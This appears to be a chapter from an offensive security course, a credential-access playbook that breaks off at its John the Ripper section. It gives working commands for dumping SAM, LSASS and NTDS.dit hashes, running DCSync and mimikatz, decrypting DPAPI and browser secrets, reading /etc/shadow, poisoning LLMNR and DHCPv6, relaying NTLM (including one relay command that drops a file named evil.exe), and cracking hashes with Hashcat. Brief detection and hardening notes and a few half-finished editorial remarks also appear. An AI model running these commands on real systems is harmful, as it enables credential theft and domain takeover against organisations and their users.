---
title: "Credential Harvesting, Dumping & Offline Password Cracking"
description: "Complete credential access playbook: Windows SAM/SYSTEM/SECURITY/NTDS.dit, LSASS minidumps, DPAPI internals, file/share/manager hunting (Snaffler, gitleaks, keepass2john), Hashcat modes & rule/mask attacks, John the Ripper, detection, and hardening."
chapter: 7
phase: "Credential Access"
difficulty: "intermediate"
order: 7
tags: ["credentials", "lsass", "dpapi", "sam", "hashcat", "john", "snaffler", "mimikatz"]
relatedLinks:
  - label: "Why Attackers Love LSASS.exe"
    href: "/blog/lsass-deep-dive/"
  - label: "Active — HTB AD Walkthrough"
    href: "/labs/active/"
---

## Mental Model

Credentials are the primary currency of enterprise post-exploitation. Recovering reusable passwords, NTLM hashes, Kerberos tickets, or DPAPI keys unlocks lateral movement, cross-domain trust traversal, and SaaS/cloud access **without firing noisy software exploits**.

---

## 1. Windows Credential Stores & Extraction Internals

| Store | Privilege Required | Contents | Primary Tools |
|---|---|---|---|
| **SAM + SYSTEM Hives** | `SYSTEM` / Local Admin / `SeBackupPrivilege` | Local account NTLM hashes (BootKey in `SYSTEM` decrypts `SAM`) | `reg save`, `impacket-secretsdump` |
| **SECURITY Hive** | `SYSTEM` / Local Admin | LSA Secrets, service passwords, DCC2 cached domain logins | `reg save`, `impacket-secretsdump` |
| **LSASS Memory** | `SYSTEM` / `SeDebugPrivilege` (non-PPL) | NTLM hashes, Kerberos TGT/TGS, WDigest cleartext (if enabled) | `mimikatz`, `comsvcs.dll`, `pypykatz` (see [LSASS deep dive](/blog/lsass-deep-dive/)) |
| **DPAPI / Vault / Browsers** | User password/hash or Domain `PVK` | Saved Chrome/Edge creds, Credential Manager, Wi-Fi/RDP creds | `SharpDPAPI`, `Seatbelt`, `mimikatz dpapi::` |
| **NTDS.dit** | Domain Admin / `DCSync` / `SeBackupPrivilege` | **Every** password hash & history in the AD domain | `impacket-secretsdump`, `ntdsutil`, `diskshadow` |

### A. Registry Hive Extraction (Offline Parse — Lowest Noise)

```cmd
# On Windows target (Admin / SYSTEM / SeBackupPrivilege)
reg save HKLM\SAM C:\Temp\sam.save
reg save HKLM\SYSTEM C:\Temp\system.save
reg save HKLM\SECURITY C:\Temp\security.save
```

```bash
# Offline parse on attacker Linux host (zero Mimikatz on target!)
impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL

# Remote extraction over SMB/RPC using admin credentials
impacket-secretsdump '<DOMAIN>/<USER>:<PASS>'@<TARGET_IP>
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' --sam --lsa

# DCSync (requires DS-Replication-Get-Changes + DS-Replication-Get-Changes-All)
impacket-secretsdump -just-dc-ntlm '<DOMAIN>/<USER>:<PASS>'@<DC_IP>
impacket-secretsdump -just-dc-user krbtgt '<DOMAIN>/<USER>:<PASS>'@<DC_IP>
```

### B. LSASS Memory Dumping (Lab / Authorized Context)

```cmd
# Native signed DLL minidump (comsvcs.dll — heavily alerted by modern EDR)
tasklist /fi "imagename eq lsass.exe"
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <LSASS_PID> C:\Temp\lsass.dmp full
```

```bash
# Parse minidump offline on Linux with pypykatz
pypykatz lsa minidump lsass.dmp
```

> **OPSEC:** Direct `OpenProcess(PROCESS_VM_READ)` against `lsass.exe` triggers **Sysmon Event ID `10`** and fails outright when **RunAsPPL** or **Credential Guard (`VTL1`)** is active. Always inspect protection status first.

### C. DPAPI & Browser Credentials

Windows protects user secrets with **DPAPI** (`Data Protection API`), encrypting blobs with a per-user MasterKey (derived from the user's password hash or the **domain DPAPI backup key `PVK`**).

```cmd
# Dump domain DPAPI backup key (requires Domain Admin)
SharpDPAPI.exe backupkey /server:<DC_FQDN> /file:dpapi.pvk

# Decrypt all user Credential Manager & Chrome blobs offline
SharpDPAPI.exe credentials /pvk:dpapi.pvk
SharpChrome.exe logins /pvk:dpapi.pvk
```

---

## 2. Credential Hunting: Files, Shares, Managers & Traffic

```powershell
# PowerShell recursive search for password-bearing config files
findstr /si "password" *.txt *.xml *.ini *.config *.ps1 *.bat 2>nul
Get-ChildItem -Path C:\ -Include *.kdbx,*.ovpn,*.pfx,*.key,unattend.xml -Recurse -ErrorAction SilentlyContinue
Get-PSReadlineOption | Select-Object -ExpandProperty HistorySavePath
```

- **SMB Shares:** Run **`Snaffler.exe -s -o snaffler.log`** (Windows) or **`nxc smb <DC_IP> -u u -p p -M spider_plus`** (Linux) to discover `.kdbx` KeePass vaults, `Groups.xml`, VPN configs, SSH keys, and SQL backups.
- **Git Repositories:** `gitleaks detect --source . -v` or `trufflehog git file://.` to find secrets committed in git history.
- **Network Captures:** Inspect authorized `.pcap` files with `tshark` / Wireshark for cleartext **HTTP Basic**, **FTP**, **Telnet**, **SNMP**, **SMTP**, **LDAP simple bind**, or **Net-NTLMv2** handshakes.

---

## 3. Offline Password Cracking (`Hashcat` & `John the Ripper`)

### Essential Hashcat Mode Reference

| Mode (`-m`) | Hash Format | Typical Source |
|---|---|---|
| **`1000`** | NTLM | `SAM`, `NTDS.dit`, `secretsdump` |
| **`2100`** | DCC2 (`mscache2`) | `SECURITY` hive (slow PBKDF2!) |
| **`5600`** | Net-NTLMv2 | `Responder`, `Inveigh`, SMB coercion |
| **`13100`** | Kerberos TGS-REP (`etype 23`, RC4) | Kerberoasting |
| **`19700`** | Kerberos TGS-REP (`etype 18`, AES-256) | Kerberoasting (modern AES) |
| **`18200`** | Kerberos AS-REP (`etype 23`) | AS-REP Roasting |
| **`13400`** | KeePass 1/2 (`.kdbx`) | `keepass2john` |
| **`1800`** | Linux `sha512crypt` (`$6$`) | `/etc/shadow` |

### Cracking Workflows & Flag Breakdown

```bash
# 1. Straight wordlist attack (-O enables optimized kernels for faster speed on short passwords)
hashcat -m 13100 hashes.txt /usr/share/wordlists/rockyou.txt -O

# 2. Rule-based mutation attack (Best64 / dive / OneRuleToRuleThemAll)
hashcat -m 5600 ntlmv2.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# 3. Targeted mask attack (-a 3: e.g., capitalized season + 4 digits + symbol)
hashcat -m 1000 ntlm.txt -a 3 'Summer?d?d?d?d!'

# 4. Show previously cracked hashes from potfile
hashcat -m 1000 ntlm.txt --show

# 5. John the Ripper (archives, KeePass databases & SSH private keys)
keepass2john vault.kdbx > keepass.hash && john --wordlist=/usr/share/wordlists/rockyou.txt keepass.hash
ssh2john id_rsa > ssh.hash && john --wordlist=/usr/share/wordlists/rockyou.txt ssh.hash
zip2john backup.zip > zip.hash && john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
```

---

## 4. Mechanics, Limits & Defensive Telemetry

### Windows Secret Stores and Extraction Paths
- **SAM/SYSTEM/SECURITY:** `SAM` stores local account password verifiers (LM/NT hashes where present) encrypted with a boot key protected by `SYSTEM`; `SECURITY` stores LSA secrets and cached domain credentials (DCC2). Dumping the hives requires sufficient privilege (SYSTEM/administrator or backup-equivalent access); `reg save` output is still a sensitive credential file and must be protected/cleaned up. Offline parsing on the attacker host avoids running credential-dumping code on the target, but the registry reads/writes and resulting files remain visible to EDR/file logging.
- **LSASS:** In traditional non-Credential Guard systems, LSASS memory holds credential material for active logon sessions; `RunAsPPL` restricts access from non-PPL user-mode callers, and Credential Guard moves protected domain secrets into VTL1. Minidump creation via signed Windows utilities (`comsvcs.dll`, Task Manager, `procdump`) may bypass some user-mode hooks but is still constrained by PPL and heavily visible in process-access/driver telemetry. A minidump is equivalent to credential theft; encrypt and delete copies when finished.
- **DCSync:** Requires replication rights (`DS-Replication-Get-Changes` and `...-All` typically on the domain root). The DC logs DS access (Directory Service Access auditing, event `4662`) with replication GUIDs; it is not a stealthy "read the database file" operation. DCSync obtains hashes/keys for accounts, not automatically plaintext passwords, and some accounts (e.g., krbtgt) require special handling because of password history/rotation.
- **DPAPI:** User DPAPI master keys are protected by the user's password/NTLM-derived key; domain backup keys protect recovery and can decrypt blobs for domain users. DPAPI decryption requires the right user context or backup key, and machine-scope secrets use DPAPI machine keys. Browser credential stores add their own encryption layers (older Chromium DPAPI vs newer app-bound keys), so `SharpChrome`/`SharpDPAPI` results depend on the browser version and logon context. Cookies/session tokens can be more immediately useful than decrypted passwords.
- **Cached domain credentials:** DCC2/MS-Cache verifiers are designed for offline domain logon and are deliberately slow to verify; they are high-value targets in `SECURITY` hives and remain outside Credential Guard's protection.

### Cracking Mechanics and Practical Limits
Kerberos and Net-NTLMv2 modes behave differently: RC4 TGS (`13100`) and AS-REP (`18200`) derive from the fast NT hash, while AES TGS (`19600`/`19700`) and DCC2 (`2100`) apply key stretching and are orders of magnitude slower per guess. Net-NTLMv2 (`5600`) caps at the network response format and requires a challenge/response pair; it is not equivalent to an NT hash for pass-the-hash (cracking reveals the password, whereas the captured response alone does not authenticate elsewhere). NTLM (`1000`), `sha512crypt` (`1800`), and KeePass KDBX (`13400`) have different memory/time profiles; GPU vs CPU selection and workload type (e.g., `-O` optimized kernels) affect speed and password-length limits. Rules expand candidates but multiply keyspace; masks are effective only for known patterns; hybrid attacks combine both. `--show` reads the potfile and can be misleading if the hash format/mode differs. Cloud cracking and distributed rigs are outside a single-host lab but follow the same key-derivation constraints.

Operational caution: cracked passwords may be reused across accounts/services; validate only within authorized scope and avoid lockout while spraying. Clean up hashes, dumps, potfiles, and temporary hive exports according to engagement data-handling rules.

### Detection & Telemetry
High-signal events include Sysmon `10` (`ProcessAccess` on `lsass.exe` with `PROCESS_VM_READ`/query rights), Sysmon `11` and Windows `4656`/`4663` for hive exports or suspicious files, security `4656`/`4663`/`4670` ACL changes, `7045` driver loads, and Directory Service `4662` replication access. Process command lines (`reg save`, `rundll32 comsvcs.dll MiniDump`, `powershell` invoking `MiniDumpWriteDump`, `mimikatz` strings) can be caught, but attackers can rename binaries or use .NET/API calls — behavior and handle access remain more robust. Credential Guard/`RunAsPPL`, LDAP/SMB signing, and least privilege reduce the value of extracted artifacts. Defenders should alert on unexpected access to LSASS/SAM/SECURITY and on `4662` from non-DC principals, and should baseline legitimate backup/EDR activity to reduce false positives.

---

## 5. Comprehensive Credential Extraction Matrix

| Target | Location / Store | Extraction Method | Requirements | Notes |
|---|---|---|---|---|
| Local Windows passwords | SAM + SYSTEM hives | `reg save`, `secretsdump LOCAL`, `nxc smb --sam` | Admin/SYSTEM/SeBackup | LM/NT hashes; modern Windows often disables LM storage |
| LSA secrets / cached domain creds | SECURITY hive | `secretsdump`/`lsadump::secrets` | SYSTEM/Backup | Service account passwords, DCC2 (`mscache2`), autologon |
| Active Directory database | `NTDS.dit` + SYSTEM | Volume shadow copy or `secretsdump` remote | DC admin/SYSTEM or DCSync rights | All domain hashes, Kerberos keys, password history |
| Logon sessions in memory | LSASS process | Mimikatz `sekurlsa::logonpasswords`, `pypykatz`, dump + parse | Local admin/SYSTEM, SeDebug; blocked by PPL/Credential Guard often | Cleartext (WDigest/SSP), NTLM, Kerberos tickets/keys; noisy |
| Kerberos tickets | Current logon sessions / `klist` | `sekurlsa::tickets`, `Rubeus dump`, `klist`, `.kirbi`/`.ccache` | Admin/SYSTEM for other sessions | PtT; TGT/TGS; AES vs RC4 |
| DPAPI secrets | Master keys, Credential Manager, Vault, browser | `dpapi::cred`, `SharpDPAPI`, `DonPAPI`, `pypykatz dpapi` | User DPAPI key or domain backup key | Credentials, Chrome cookies/logins, RDP, certificates |
| Browser data | Chrome/Edge `Login Data`/`Cookies`, Firefox `logins.json`/`key4.db` | `SharpChrome`, `lazagne`, `DonPAPI`, `Firefox Decrypt` | User context/DPAPI | Session cookies may bypass MFA |
| Linux shadow hashes | `/etc/shadow` | Read as root, `unshadow`, `john`/`hashcat` | Root or readable backup | sha512crypt, yescrypt, bcrypt, etc. |
| SSH private keys | `~/.ssh/id_*`, configs, backups | File read / leftover configs | User/root access | Passphrase cracking with `ssh2john` |
| Cloud credentials | `~/.aws`, `~/.azure`, `~/.config/gcloud`, env, instance metadata | CLI/token theft | File/env/metadata access | Short-lived tokens; check permissions |
| Application secrets | `.env`, `wp-config.php`, configs, git, CI vars | Grep/trufflehog/gitleaks/secret scanners | File read | DB/app credentials often reused |
| Network challenge/response | LLMNR/NBT-NS/mDNS, SMB, HTTP, LDAP | Responder/Inveigh/mitm6, relay capture | Same L2 segment or coercion | NetNTLMv1/v2; relay or crack |
| Kerberos roastable material | AS-REP, TGS-REP | `GetNPUsers`, `GetUserSPNs`, Rubeus, `nxc` | Domain reachability, valid username or auth | AS-REP no preauth / SPN accounts |
| gMSA / LAPS | AD attributes | `gMSADumper`, `Get-LapsADPassword`, `nxc`/`bloodyAD` | Read rights on attributes | Password retrieval, not hash cracking |
| Credential files/managers | KeePass `.kdbx`, WinSCP/PuTTY, RDCman, `unattend.xml`, GPP | `*2john`, `keepassxc-cli`, `GPP` decrypt | File read; master password for encrypted vaults | High value; crack offline |

**Key distinction:** a password **hash** (NTLM) can sometimes be used directly for pass-the-hash; a captured **Net-NTLMv2 challenge/response** cannot be used directly for PtH and must be cracked or relayed. A Kerberos **TGS/TGT** ticket or certificate may authenticate without ever recovering a password. A **cleartext password** enables broad reuse but may be blocked by MFA on interactive paths.

---

## 6. Windows Credential Dumping Deep Dive

### Hives, Secrets and DCSync

```cmd
:: Local hives (requires admin/SYSTEM; prefer offline parsing on attacker)
reg save HKLM\SAM C:\Temp\sam.hive /y
reg save HKLM\SYSTEM C:\Temp\system.hive /y
reg save HKLM\SECURITY C:\Temp\security.hive /y

:: Remote SAM/LSA extraction with credentials (NetExec)
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' --sam
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' --lsa
nxc smb <DC_IP> -u '<USER>' -p '<PASS>' --ntds
nxc smb <TARGET_IP> -u '<USER>' -H '<NT_HASH>' --sam --lsa
```

```bash
# Impacket secretsdump (local files, remote SAM/LSA, DCSync)
impacket-secretsdump -sam sam.hive -system system.hive -security security.hive LOCAL
impacket-secretsdump -ntds ntds.dit -system system.hive LOCAL
impacket-secretsdump '<DOMAIN>/<USER>:<PASS>@<TARGET_IP>'
impacket-secretsdump -just-dc -just-dc-user krbtgt '<DOMAIN>/<USER>:<PASS>@<DC_IP>'
impacket-secretsdump -just-dc-ntlm '<DOMAIN>/<USER>:<PASS>@<DC_IP>'
impacket-secretsdump -hashes :<NT_HASH> -dc-ip <DC_IP> '<DOMAIN>/<USER>@<DC_IP>'
```

**Mimikatz (lab/authorized)**:

```text
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "sekurlsa::ekeys" "sekurlsa::tickets" exit
mimikatz.exe "privilege::debug" "lsadump::sam" "lsadump::secrets" exit
mimikatz.exe "lsadump::dcsync /domain:corp.local /user:krbtgt" exit
mimikatz.exe "lsadump::dcsync /domain:corp.local /all /csv" exit
mimikatz.exe "dpapi::chrome /in:%LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data /unprotect" exit
mimikatz.exe "dpapi::cred /in:%APPDATA%\Microsoft\Credentials\<GUID>" exit
mimikatz.exe "crypto::certificates /systemstore:local_machine /export" exit
```

Modern defenses: **Credential Guard** moves NTLM/Kerberos secrets into VTL1; **LSA protection (`RunAsPPL`)** restricts user-mode LSASS access; **Protected Users** disables NTLM/cached credentials and enforces stronger Kerberos settings; **Windows Defender Attack Surface Reduction** and EDR flag LSASS access. `mimikatz` may still recover non-protected secrets from tickets or DPAPI, but don't assume it yields plaintext on hardened hosts.

### LSASS Minidump Alternatives & Offline Parsing

Signed Windows binaries can create a process dump; PPL/Credential Guard may block or the dump may contain no protected secrets.

```cmd
:: Sysinternals ProcDump (if allowed)
procdump.exe -accepteula -ma lsass.exe C:\Temp\lsass.dmp
:: Native signed DLL minidump (comsvcs.dll) — heavily detected
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <LSASS_PID> C:\Temp\lsass.dmp full
:: Task Manager: Details -> lsass.exe -> Create dump file (interactive admin)
```

```bash
# Offline parsing on Linux
pypykatz lsa minidump lsass.dmp
pypykatz lsa minidump lsass.dmp -o lsass_parsed.json
# Registry offline from hives
pypykatz registry --sam sam.hive --system system.hive --security security.hive
pypykatz dpapi chrome --local-state "Local State" --cookies Cookies --logins "Login Data" 2>/dev/null
```

Some tools such as `nanodump` or custom dump implementations reduce signatures but still create minidumps and access LSASS; EDR kernel callbacks/ETW often detect handle acquisition and dump writes. Always treat dumps as highly sensitive and delete them after parsing.

### DPAPI, Browser, and Credential Manager

- **DPAPI user scope:** encrypted blobs under `%APPDATA%\Microsoft\Credentials`, `%LOCALAPPDATA%\Microsoft\Credentials`, `%APPDATA%\Microsoft\Protect`, browser profiles. Decryption requires the user's DPAPI master key (derived from password/NTLM or accessible in user context).
- **DPAPI machine scope:** `%PROGRAMDATA%\Microsoft\Protect`, machine credentials; requires SYSTEM or machine key.
- **Domain backup key:** when obtained from a DC (Domain Admin/Backup), any domain user's DPAPI blobs can be decrypted offline (e.g., `dpapi::masterkey`, `SharpDPAPI backupkeys` → `dpapi::cred /masterkey`).
- **Browser:** Chrome/Edge newer versions protect cookies with app-bound encryption keys (v20 cookie encryption) tied to the OS user/TPM context; copying the user data folder to another machine may fail. `SharpChrome`/`lazagne`/`DonPAPI` work only when their supported decryption path exists. Firefox uses `key4.db` + `logins.json`.
- **RDP saved credentials / cmdkey:** `cmdkey /list`, registry `HKCU\Software\Microsoft\Terminal Server Client\Servers`, DPAPI-protected `.rdp` files; `runas /savecred` can launch processes with saved creds if interactive.
- **KeePass/WinSCP/PuTTY:** config files may contain session hosts/usernames; encrypted passwords require master password/key file. `keepass2john` + John/Hashcat mode `13400`.

### Cached Tickets and Kerberos Material

```cmd
klist
klist purge
:: Export/import tickets with Rubeus (authorized lab)
Rubeus.exe dump /nowrap
Rubeus.exe dump /luid:0x123456 /service:krbtgt /nowrap
Rubeus.exe ptt /ticket:<BASE64_TICKET>
```

Ticket location: `%KUSER_SHARED_DATA%\...`? Better not specify; `klist` shows TGT/TGS; `Rubeus dump` / Mimikatz `sekurlsa::tickets` extracts from LSASS. `.kirbi` is Windows ticket format; `.ccache` is MITRE/Impacket/Linux Kerberos credential cache. Convert with `impacket-ticketConverter ticket.kirbi ticket.ccache` or `Rubeus ptt /ticket:...`.

---

## 7. Linux Credential Harvesting

```bash
# Shadow hashes and cracking prep
sudo cat /etc/shadow 2>/dev/null || cat /etc/shadow 2>/dev/null
unshadow /etc/passwd /etc/shadow > unshadowed.txt
# Identify hash types from $id$ prefix, e.g. $6$ = sha512crypt, $y$ = yescrypt, $2b$ = bcrypt
awk -F: '$2 ~ /^\$/ {print $1":"$2}' /etc/shadow
john --wordlist=/usr/share/wordlists/rockyou.txt --format=sha512crypt unshadowed.txt 2>/dev/null
hashcat -m 1800 unshadowed.txt /usr/share/wordlists/rockyou.txt
```

- **SSH keys:** `~/.ssh/id_rsa`, `id_ed25519`, `/etc/ssh/ssh_host_*_key`, backups; `ssh2john id_rsa > ssh.hash` then John with `--format=ssh`. Authorized_keys writable → persistence/access. `ssh-agent`: `SSH_AUTH_SOCK` environment; `ssh-add -L` lists loaded keys, and `ssh-keygen -y` can read public material; accessing the agent socket allows signing without copying private key (requires same user/privileged access).
- **Shell history & env:** `~/.bash_history`, `~/.zsh_history`, `.python_history`, `.mysql_history`, `.psql_history`, `.viminfo`, `/proc/*/environ`, `/proc/*/cmdline`; grep for `pass`, `token`, `key`, `mysql -p`, `curl -u`.
- **Application/config files:** `.env`, `wp-config.php`, `config.php`, `settings.py`, `appsettings.json`, `web.config`, `docker-compose.yml`, `.aws/credentials`, `.azure/`, `.kube/config`, `.docker/config.json`, `.npmrc`, `.pypirc`, `.git-credentials`, `.netrc`, `.pgpass`, `.my.cnf`, `.config/gcloud/`, Jenkins `credentials.xml`, Ansible vault, Terraform state/`.tfvars` (often contain secrets).
- **Databases and logs:** SQLite files, local MySQL/PostgreSQL dumps, `/var/log` auth logs, backup archives, `/var/backups`, `/opt`, `/srv`, `/var/www`. Use `grep -R`/`trufflehog`/`gitleaks` in authorized scope and record evidence paths.
- **Kubernetes/Docker:** `/var/run/secrets/kubernetes.io/serviceaccount/token`, projected volumes, Docker inspect env/config (`docker inspect <container>` exposes env), container logs, image layers (`docker save`/`skopeo`), `.kube/config` kubeconfig with embedded certs/tokens.

---

## 8. Network Credential Capture: Responder, Inveigh, mitm6 & NTLM Relay

### LLMNR/NBT-NS/mDNS Poisoning

Windows hosts fall back to broadcast name resolution when DNS fails. An attacker on the same L2 segment can answer those broadcasts with their IP and capture Net-NTLM (NTLMv1/v2) hashes from SMB/HTTP authentication attempts.

```bash
# Linux: Responder (capture mode only; do not relay while capture-mode poisoning is on)
sudo responder -I eth0 -rdwv
# -r: enable NBT-NS, -d: DHCP, -w: WPAD, -v: verbose; review Responder.conf first
# Captured hashes are typically in /usr/share/responder/logs/*.txt
# Crack Net-NTLMv2 offline with hashcat -m 5600
hashcat -m 5600 responder_hashes.txt /usr/share/wordlists/rockyou.txt

# Disable poisoning to prevent conflicts with ntlmrelayx (set SMB=Off, HTTP=Off in Responder.conf) then relay
impacket-ntlmrelayx -tf relay_targets.txt -smb2support
```

```powershell
# Windows: Inveigh (run as admin in a dedicated lab/approved segment)
Import-Module .\Inveigh.ps1
Invoke-Inveigh -ConsoleOutput Y -NBNS Y -mDNS Y -Challenge 1122334455667788 -Help N
Get-Inveigh -ConsoleOutput Y
Stop-Inveigh
```

**Inveigh alternatives:** `.NET` `Inveigh.exe` has similar functionality; `Responder` and `Inveigh` both create spoofed name-resolution responses and listen on SMB/HTTP/LDAP etc. Modern DNS/LLMNR policies and SMB signing reduce or block impact; never poison networks without authorization.

### mitm6 + DHCPv6 DNS Takeover

`mitm6` answers DHCPv6/router advertisements on IPv6-enabled networks where IPv6 is not actively managed, becoming the default IPv6 DNS server. Windows may then authenticate to the attacker's DNS/server via WPAD or network traffic, producing NTLM credentials for relay.

```bash
# Authorized IPv6-enabled lab/segment
sudo mitm6 -d corp.local -i eth0
# In another terminal, relay LDAP/LDAPS when triggered
impacket-ntlmrelayx -6 -tf relay_targets.txt -wh wpad.corp.local -smb2support -e evil.exe
# LDAP relay for ACL/shadow credential/RBCD changes (requires signing not enforced)
impacket-ntlmrelayx -6 -t ldaps://dc.corp.local -wh wpad.corp.local -smb2support --shadow-credentials --shadow-target victim
```

**Defenses:** disable IPv6 if not needed, prevent rogue DHCPv6/RA (RA Guard, DHCPv6 Guard), require LDAP/LDAPS signing and channel binding, enforce SMB signing, enable LDAP security, monitor `mitm6` behavior (DHCPv6 traffic), and use EPA.

### NTLM Relay Targets

NTLM relay authenticates a captured NTLM exchange to another service on the same session unless **MIC/EPA/channel binding/signing** prevents it. Relay opportunities depend on target protocol and configuration:

| Target | Relay Utility | Notes |
|---|---|---|
| SMB | `ntlmrelayx -tf` → SAM/LSA, command exec | SMB signing disabled; often dumps local SAM |
| LDAP/LDAPS | ACL changes, add computer, shadow credentials, RBCD, DCSync rights | LDAP signing/channel binding must not be enforced; LDAPS still relays if EPA not required |
| HTTP/WSUS | `--adcs`, WSUS/ADCS enrollment, HTTP services | Often paired with ADCS ESC8 web enrollment |
| MSSQL | SQL queries / `xp_cmdshell` if relayed user is sysadmin | Requires SQL auth relay support and privileges |
| WinRM / RDP | Limited; inspect current Impacket capabilities | Often restricted/EPA; do not assume |

```bash
# Relay to LDAPS for shadow credentials on a victim account
impacket-ntlmrelayx -t ldaps://<DC_IP> --shadow-credentials --shadow-target <victim>
# Relay to ADCS HTTP enrollment (ESC8), request a certificate for the relayed machine/user
impacket-ntlmrelayx -t http://<CA_HOST>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
# Relay to SMB with a command (authorized lab)
impacket-ntlmrelayx -t smb://<TARGET_IP> -smb2support -c "whoami"
```

Coercion triggers (PetitPotam, PrinterBug, DFSCoerce, EFSRPC, ShadowCoerce) can make a machine authenticate to an attacker host; see Chapter 10 for those commands and patch requirements.

---

## 9. Password Cracking Engineering: Hashcat

### Hash Mode Reference (validate with `hashcat --example-hashes`)

| Mode | Algorithm / Format | Typical Hash Source | Relative Speed |
|---|---|---|---|
| `0` | MD5 | Apps, legacy web | Very fast |
| `100` | SHA1 | Apps, legacy web | Fast |
| `1400` | SHA2-256 | Apps, certificates | Fast |
| `1700` | SHA2-512 | Linux/Unix, apps | Fast |
| `3000` | LM | Legacy Windows | Extremely fast |
| `1000` | NTLM | SAM, NTDS, secretsdump | Very fast |
| `2100` | DCC2 (`mscache2`) | SECURITY hive cached domain creds | Very slow (PBKDF2) |
| `500` | md5crypt `$1$` | Legacy Unix / appliances | Moderate |
| `1800` | sha512crypt `$6$` | Linux `/etc/shadow` | Slow |
| `7400` | sha256crypt `$5$` | Linux `/etc/shadow` | Slow |
| `3200` | bcrypt `$2*$` | Linux/apps | Slow, GPU-limited |
| `5500` | NetNTLMv1 / ESS | Responder, legacy networks | Fast |
| `5600` | NetNTLMv2 | Responder, coercion, relay capture | Fast |
| `7500` | Kerberos 5 AS-REQ Pre-Auth etype 23 | Kerberos preauth capture/bruteforce | Fast |
| `18200` | Kerberos 5 AS-REP etype 23 (RC4) | AS-REP roasting (no preauth) | Fast |
| `13100` | Kerberos 5 TGS-REP etype 23 (RC4) | Kerberoasting | Fast |
| `19600` | Kerberos 5 TGS-REP etype 17 (AES-128) | Kerberoasting AES-128 | Slower |
| `19700` | Kerberos 5 TGS-REP etype 18 (AES-256) | Kerberoasting AES-256 | Slower |
| `19800` | Kerberos 5 Pre-Auth etype 17 (AES-128) | Kerberos preauth AES-128 | Slower |
| `19900` | Kerberos 5 Pre-Auth etype 18 (AES-256) | Kerberos preauth AES-256 | Slower |
| `13400` | KeePass 1/2 (`.kdbx`) | KeePass databases | Slow + memory |
| `11600` | 7-Zip | Encrypted archives | Slow |
| `12500` | RAR3-HP | Legacy RAR archives | Slow |
| `13000` | RAR5 | RAR5 archives | Slow |
| `13600` | WinZip | Encrypted ZIP | Moderate |
| `16500` | JWT (HS256) | JWT HMAC secret cracking | Depends on secret/iterations? Fast |
| `22000` | WPA-PBKDF2-PMKID+EAPOL | Wi-Fi captures | Slow PBKDF2 |
| `9600` / `9500` / `9400` | MS Office 2013/2010/2007 | Office documents | Slow PBKDF2 |

Always confirm mode numbers and hash formatting with `hashcat --example-hashes` or the official wiki; some Office/archive modes have separate variants (e.g., Office 2013 SHA-512, RAR with headers) and wrong mode selection yields false negatives.

### Attack Modes and Flag Anatomy

```bash
# Backend / benchmark discovery
hashcat -I
hashcat -b -m 1000
hashcat -b -m 13100

# Attack modes:
# -a 0 straight wordlist
# -a 1 combination of two wordlists
# -a 3 brute-force / mask
# -a 6 wordlist + mask (append mask)
# -a 7 mask + wordlist (prepend mask)
# Example: base password + 4 digits
hashcat -m 1000 ntlm.txt rockyou.txt -a 6 '?d?d?d?d' -r best64.rule

# Mask attack: 8-char uppercase/lowercase/digit pattern, incremental length
hashcat -m 1000 ntlm.txt -a 3 '?u?l?l?l?d?d?d?d' -O -w 3
hashcat -m 1000 ntlm.txt -a 3 '?u?l?l?l?l?l?l?d' --increment --increment-min 6 --increment-max 10

# Custom charsets: -1 digits, -2 symbols
hashcat -m 1000 ntlm.txt -a 3 -1 0123456789 -2 '!@#$' 'Summer?1?1?1?1?2'

# Rule-based mutation
hashcat -m 5600 ntlmv2.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule -O
hashcat -m 1000 ntlm.txt rockyou.txt -r /usr/share/hashcat/rules/dive.rule
hashcat -m 1000 ntlm.txt rockyou.txt -r /usr/share/hashcat/rules/OneRuleToRuleThemAll.rule

# Session management and status
hashcat -m 1000 ntlm.txt rockyou.txt -O --session=eng1 --status --status-timer=30
hashcat --session=eng1 --restore
hashcat -m 1000 ntlm.txt --show
hashcat -m 1000 ntlm.txt --left
hashcat -m 1000 ntlm.txt --remove

# Username-included files (user:hash) and output file
hashcat -m 1000 dump.txt rockyou.txt --username -o cracked.txt

# Generate candidates/rules for review
hashcat -m 1000 ntlm.txt --stdout -a 3 '?d?d?d?d' | head
hashcat -m 1000 ntlm.txt --stdout -r best64.rule | head
```

Useful options: `-O` optimized kernels (limited max password length), `-w 1..4` workload profile, `--kernel-accel`/`--kernel-loops` for tuning, `--force` only if backend/warnings are understood, `--runtime 3600` and `--status` for bounded runs, `--potfile-path` for engagement isolation, `--outfile-format` for custom output, `-d 1,2` device selection, `--hwmon-disable`/`--temperature-abort` to avoid thermal throttling, `--increment*` for variable length, `--username` for `user:hash`, and `--remove` to trim the hash file.

### Custom Rules and Targeted Strategy

Examples of hashcat rule syntax: `c` capitalizes first letter, `u` uppercases all, `l` lowercases all, `sXY` replaces X with Y, `$!` appends `!`, `^1` prepends `1`, `d` duplicates the word, `r` reverses, `T0` toggles case at position 0, `p`? Use `hashcat --help` / rule wiki for full syntax. Build custom rules from target-specific mutations (company name + season/year, username patterns, password policy minimum length, observed password conventions).

Practical cracking order:

1. **Triage hashes:** identify format/type, remove duplicates/already cracked (`--show`), group by mode, count.
2. **Fast wins:** common wordlists with `best64.rule`; check empty/default passwords; username-based transforms.
3. **Targeted dictionaries:** CeWL/custom wordlists from website, company names, project names, sports/geography; combine with seasons/years/symbol patterns.
4. **Rule escalation:** `OneRuleToRuleThemAll`, `dive.rule`, hybrid masks for predictable suffixes (`?d?d?d?d`, `?d?d?d?d?2`), keyboard walks.
5. **Expensive modes last:** DCC2, bcrypt/yescrypt, AES Kerberos, KeePass/archives may be infeasible on a single GPU; prioritize accessible hashes first and use GPU/cloud/distributed cracking per engagement constraints.
6. **Stop/verify:** preserve potfile, verify cracked creds against lab/target authentication only within scope, respect lockout policies.

---

## 10. John the Ripper & Archive/Crypto Cracking

```bash
# Discover supported formats (Jumbo builds include many formats)
john --list=formats | head -40
john --list=build-info

# Wordlist + rules; format options
